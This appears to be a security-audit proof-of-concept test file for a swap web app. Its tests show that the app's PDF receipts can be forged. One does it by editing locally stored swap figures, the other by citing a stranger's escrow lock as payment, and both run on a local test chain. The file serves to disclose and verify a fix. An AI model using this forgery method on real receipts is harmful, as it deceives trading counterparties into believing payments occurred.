// In-process EVM with the real escrow. The receipt ("Download receipt (PDF)") takes its headline
// figures (amounts, price, both parties) from the swap record in this browser's storage, which its
// holder can edit, and checks only the IceRoot leg against them. The Ethereum leg is any lock id
// the record names: buildReceipt never compares its sender, recipient, token, amount or hash lock
// with the order. The badge "COMPLETED" needs only that lock to be claimed.
//
// A. The forger swaps between two of their own addresses: 0.001 ETH from one to the other, through
//    the real escrow, with the hash lock of a ROOT lock between two of their own IceRoot addresses
//    (cheap: both come back). The record is then edited to say 500 ETH. The receipt reads "COMPLETED",
//    "Sale of 10 ROOT for 500 ETH", price 50 ETH per ROOT, with genuine transaction links.
// B. The Ethereum leg is somebody else's swap (other addresses, another hash lock): still
//    "COMPLETED", with that stranger's transactions as the proof.
//
// Run: node --test audit8/web/poc-1-receipt-forged-figures.test.mjs
// This PoC asserts the bad behaviour; it fails once patch 01 is in place.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash, randomBytes } from "node:crypto";
import { localEvm } from "../../test/helpers/evm.mjs";

const R = process.env.TIDELOCK_ROOT ? `${process.env.TIDELOCK_ROOT.replace(/\/$/, "")}/` : "../../";
const { buildReceipt, receiptPdf } = await import(`${R}src/client/report.mjs`);
const NATIVE = "0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE";
const ZERO = "0x0000000000000000000000000000000000000000";
const ICE_A = `tice1${"q".repeat(58)}`, ICE_B = `tice1${"p".repeat(58)}`;
const pair = () => { const s = randomBytes(32).toString("hex"); return { secret: s, hashLock: createHash("sha256").update(Buffer.from(s, "hex")).digest("hex") }; };
const pdfText = (bytes) => Buffer.from(bytes).toString("latin1");

async function setup() {
  const evm = await localEvm();
  const escrow = await evm.deploy("SwapEscrow", [ZERO, [NATIVE], [10n ** 21n]]);
  /** A lock from account `from` to `to` of `amount` wei, claimed with its secret. Returns the lock id. */
  async function claimedLock(from, to, amount, { secret, hashLock }) {
    const r = await escrow.as(from).write("lock", [NATIVE, evm.accounts[to], amount, `0x${hashLock}`, BigInt((await evm.now()) + 3 * 3600)], amount);
    const ev = await evm.pub.getContractEvents({ address: escrow.address, abi: escrow.abi, eventName: "Locked", blockHash: r.blockHash });
    const lockId = ev[0].args.lockId;
    await escrow.as(9).write("claim", [lockId, `0x${secret}`]);
    return lockId.slice(2);
  }
  // A sale record as the page keeps it in localStorage (tidelock/v1/swaps).
  const record = ({ hashLock, userEvm, resolverEvm, tokenAmount, resolverLock }) => {
    const id = randomBytes(32).toString("hex");
    return {
      id, side: "sell", state: "completed",
      request: { id, side: "sell", rootAmount: (10n * 10n ** 18n).toString(), userIce: ICE_A, userEvm, token: NATIVE, escrow: escrow.address, evmChainId: 31337, iceGenesis: "ab".repeat(32), hashLock },
      quote: { requestId: id, resolverEvm, resolverIce: ICE_B, tokenAmount, validUntil: Math.floor(Date.now() / 1000), risk: { ok: true, checked: ["lists"], at: Math.floor(Date.now() / 1000) } },
      userLock: "77".repeat(32), resolverLock, lockedAt: Math.floor(Date.now() / 1000) - 600,
    };
  };
  // The IceRoot leg as every relay reports it: the forger's own claimed ROOT lock, A -> B, 10 ROOT.
  const iceLockOf = (hashLock) => async () => ({ sender: ICE_A, recipient: ICE_B, amount: (10n * 10n ** 18n).toString(), hashLock, state: "claimed", createdHeight: 100, closedHeight: 120, expiryHeight: 4000 });
  const market = (hashLock) => ({ evmPub: evm.pub, market: { escrow: escrow.address }, fromBlock: 0, iceLock: iceLockOf(hashLock) });
  return { evm, escrow, claimedLock, record, market };
}

test("A: a self-swap of 0.001 ETH becomes a receipt for 500 ETH", { timeout: 120_000 }, async () => {
  const { evm, claimedLock, record, market } = await setup();
  const k = pair();
  const lockId = await claimedLock(2, 1, 10n ** 15n, k); // 0.001 ETH, forger's address 2 -> forger's address 1
  const rec = record({ hashLock: k.hashLock, userEvm: evm.accounts[1], resolverEvm: evm.accounts[2], tokenAmount: (500n * 10n ** 18n).toString(), resolverLock: lockId });
  const r = await buildReceipt(market(k.hashLock), rec, { token: { symbol: "ETH", decimals: 18 }, links: { evmTx: "https://sepolia.etherscan.io/tx/{id}" } });
  assert.equal(r.outcome, "completed");
  assert.equal(r.amounts.token, "500", "the headline amount is the edited one");
  assert.equal(r.amounts.pricePerRoot, "50");
  assert.equal(r.evmLeg.amount, "0.001", "while the chain says 0.001 ETH");
  const s = pdfText(await receiptPdf(r));
  assert.match(s, /\(Sale of 10 ROOT for 500 ETH\) Tj/);
  assert.match(s, /\(COMPLETED\) Tj/);
});

test("B: somebody else's claimed lock serves as the Ethereum leg", { timeout: 120_000 }, async () => {
  const { evm, claimedLock, record, market } = await setup();
  const mine = pair(), theirs = pair();
  const lockId = await claimedLock(5, 6, 3n * 10n ** 18n, theirs); // a stranger's swap: 5 -> 6, its own hash lock
  const rec = record({ hashLock: mine.hashLock, userEvm: evm.accounts[1], resolverEvm: evm.accounts[2], tokenAmount: (3n * 10n ** 18n).toString(), resolverLock: lockId });
  const r = await buildReceipt(market(mine.hashLock), rec, { token: { symbol: "ETH", decimals: 18 }, links: {} });
  assert.equal(r.outcome, "completed");
  assert.notEqual(r.evmLeg.hashLock, r.hashLock, "the two legs do not even share a hash lock");
  assert.equal(r.evmLeg.to.toLowerCase(), evm.accounts[6].toLowerCase(), "and the tokens went to a stranger");
  assert.equal(r.you.evm, evm.accounts[1], "while the receipt names the forger as the one paid");
  assert.equal(r.secret, theirs.secret, "the 'secret revealed by the claim' does not open the receipt's hash lock");
});

test("control (passes before and after the patch): a genuine sale's receipt is complete", { timeout: 120_000 }, async () => {
  const { evm, claimedLock, record, market } = await setup();
  const k = pair();
  const lockId = await claimedLock(2, 1, 3n * 10n ** 18n, k); // the resolver (2) pays the user (1) 3 ETH
  const rec = record({ hashLock: k.hashLock, userEvm: evm.accounts[1], resolverEvm: evm.accounts[2], tokenAmount: (3n * 10n ** 18n).toString(), resolverLock: lockId });
  const r = await buildReceipt(market(k.hashLock), rec, { token: { symbol: "ETH", decimals: 18 }, links: { evmTx: "https://sepolia.etherscan.io/tx/{id}" } });
  assert.equal(r.outcome, "completed");
  assert.equal(r.amounts.token, "3");
  assert.equal(r.evmLeg.amount, "3");
  assert.equal(r.secret, k.secret);
  assert.deepEqual(r.problems ?? [], []);
  assert.match(pdfText(await receiptPdf(r)), /\(COMPLETED\) Tj/);
});
